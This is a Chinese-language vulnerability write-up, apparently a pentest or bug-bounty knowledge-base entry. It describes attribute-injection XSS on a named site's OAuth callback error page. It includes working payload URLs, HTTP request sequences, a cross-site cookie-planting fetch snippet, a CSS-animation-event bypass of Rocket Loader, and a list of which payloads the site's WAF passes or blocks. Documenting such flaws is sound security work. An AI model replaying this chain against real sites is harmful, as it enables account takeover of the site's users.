# OAuth 错误页 origin 未做 HTML 属性编码 → CSS 动画事件绕过 Rocket Loader → 零交互同源脚本执行

## 结论
`/sns/{facebook|google}/login?origin=` 的 origin 经白名单校验后写入服务端会话，
OAuth 回调错误页把它原样拼进 `<a href="ORIGIN" class="btw" ...>`，双引号不做实体编码。
origin 里的 `"` 可终止 href 并注入**独立属性**（标签本身会被 `strip_tags` 剥掉）。

旧结论「CF Rocket Loader 守卫阻断 inline handler、只能证明属性注入」**已被推翻**：
改为注入 `style` + CSS 动画事件（`onanimationstart` / `onanimationiteration`），
事件在 Rocket Loader 初始化**之后**才触发，此时 `window.__cfRLUnblockHandlers === true`，
守卫 `if (!window.__cfRLUnblockHandlers) return false;` 放行 → 零交互同源任意 JS。

## 前置
1. origin 必须过白名单：payload 以 `https://www.<BRAND>/` 起头。
2. 受害者浏览器需持有该 origin 的会话 cookie（`seagm_store_id`, SameSite=None），
   由于 `SameSite=None`，**第三方页面可跨站种入**（无需受害者与目标站交互）：
   ```js
   await fetch('https://<HOST>/sns/facebook/login?origin=<payload>',
               {mode:'no-cors', credentials:'include'});
   ```
3. 直连源站判定：`curl --noproxy '*'`（有系统代理时拿到边缘页，易误判）。
4. 目标 CSS 里要有可用的 `@keyframes` 名（本例 `/skin/css/component-*.min.css`
   定义了 `@keyframes btwloadingdot`）；否则动画不触发。

## 复现步骤

### 1) 种会话（payload 过白名单）
```http
GET /sns/facebook/login?origin=https%3A%2F%2Fwww.<BRAND>%2F%22%20style%3D%22animation%3Abtwloadingdot%201s%202s%22%20onanimationstart%3D%22id%3D1%22%20x%3D%22 HTTP/2
Host: <HOST>
```
期望：
```http
HTTP/2 302
location: https://www.facebook.com/v19.0/dialog/oauth?...&state=<32hex>
set-cookie: seagm_store_id=<sid>; path=/; domain=.<BRAND>; secure; HttpOnly; SameSite=None
```

### 2) 取回调错误页
```http
GET /sns/facebook/callback?error=access_denied&state=x HTTP/2
Host: <HOST>
Cookie: seagm_store_id=<sid>
```
命中回显（属性原样落地，未编码）：
```html
<a href="https://www.<BRAND>/" style="animation:btwloadingdot 1s 2s"
   onanimationstart="if (!window.__cfRLUnblockHandlers) return false; id=1"
   x="" class="btw" color="outline">
```

### 3) 浏览器零交互确认
Playwright/Chromium 打开上述回调页，**不做点击/聚焦**，轮询：
```js
document.querySelector('a.btw').id
```
约 2–3s 后变为 `"1"`（记录形如 `{"id":"1","rf":true,"n":1,"st":"running"}`）。
无限循环变体 `onanimationiteration="id=1"` 同样自动执行。

> 交互期路径亦可（旧证据，仍成立）：`onclick="id=1"` 变体在
> `dispatchEvent(new MouseEvent('click'))` 后 a.id 由空变 "1"（`rf:true`）。

### 4) 跨站种入 → 链闭合
第三方页面内：
```js
await fetch('https://<HOST>/sns/facebook/login?origin=<payload>',
            {mode:'no-cors', credentials:'include'});   // → {"ok":true,"type":"opaque"}
// cookie jar 出现 seagm_store_id(.seagm.com)
// 同浏览器上下文导航 /sns/facebook/callback?error=access_denied&state=x
// → 200，正文含注入 payload
```

### 5) 属性注入基线（最小化）
```text
origin = https://www.<BRAND>/x%22y
回调页：<a href="https://www.<BRAND>/x"y" class="btw" color="outline">
```
```text
标签注入对照 origin = https://www.<BRAND>/"><b>XY</b>
渲染：href="https://www.<BRAND>/">XY"      ← <b> 被 strip_tags 删除
```

## 判据
- 成立：回调页原文出现未编码裸引号并产生独立属性；且动画事件属性在无交互下把目标 DOM 改掉。
- 属性注入 ≠ 脚本执行：必须验证 handler 真跑（查动画事件/poll DOM），不能只看 autofocus。
- 不成立：引号变成 `&quot;`/`&#34;`，或 origin 整体 HTML 实体化；或页面无可用 @keyframes。

## WAF 边界（实测）
- 放行：`onclick`、`onanimationstart`、`style`、`ping`、`id=1`。
- 403：含 `window.` / `alert(` / `location=` / `this.id` 的载荷；`<script`、`<img` 等标签载荷。
- 因此利用面锁定为**属性注入 + 事件属性**，标签注入被双层拦截。

## 失败时的常见原因
1. origin 不以 `https://www.<BRAND>/` 起头 → 白名单拒绝，回调页回落默认值。
2. 打 callback 时没带第 1 步的 cookie / 换了出口 IP（会话与源 IP 绑定）→ 页面不含 payload。
3. 手动二次编码（`%2522`）→ 页面只见 `%22` 文本。
4. CF Managed Challenge 先回 403 `cf-mitigated: challenge`，需先过边缘。
5. 用了标签而非属性 → strip_tags 删除；或动画名在站点 CSS 中不存在 → 永不触发。
6. 站点后续加 HTML 实体编码 → 裸引号变 `&quot;`，本条失效。

## 影响
member.seagm.com 同源任意 JS：可读非 HttpOnly cookie、以受害者会话向 `/ucp` 等同源接口发已认证请求。
HttpOnly 的 `seagm_store_id` 不能直接读，但同源脚本可代用户操作/读取账户页，构成账号接管面。
会话虽与源 IP 绑定、需先种 origin，但已证实第三方页面可跨站种入，远程可利用。

## 关联
同一 `/sns/*/login?origin=` 参数另有服务端 URL 解析差异导致的开放重定向
（见 kb `sso-logout-origin-backslash-userinfo-parse-diff-open-redirec`）。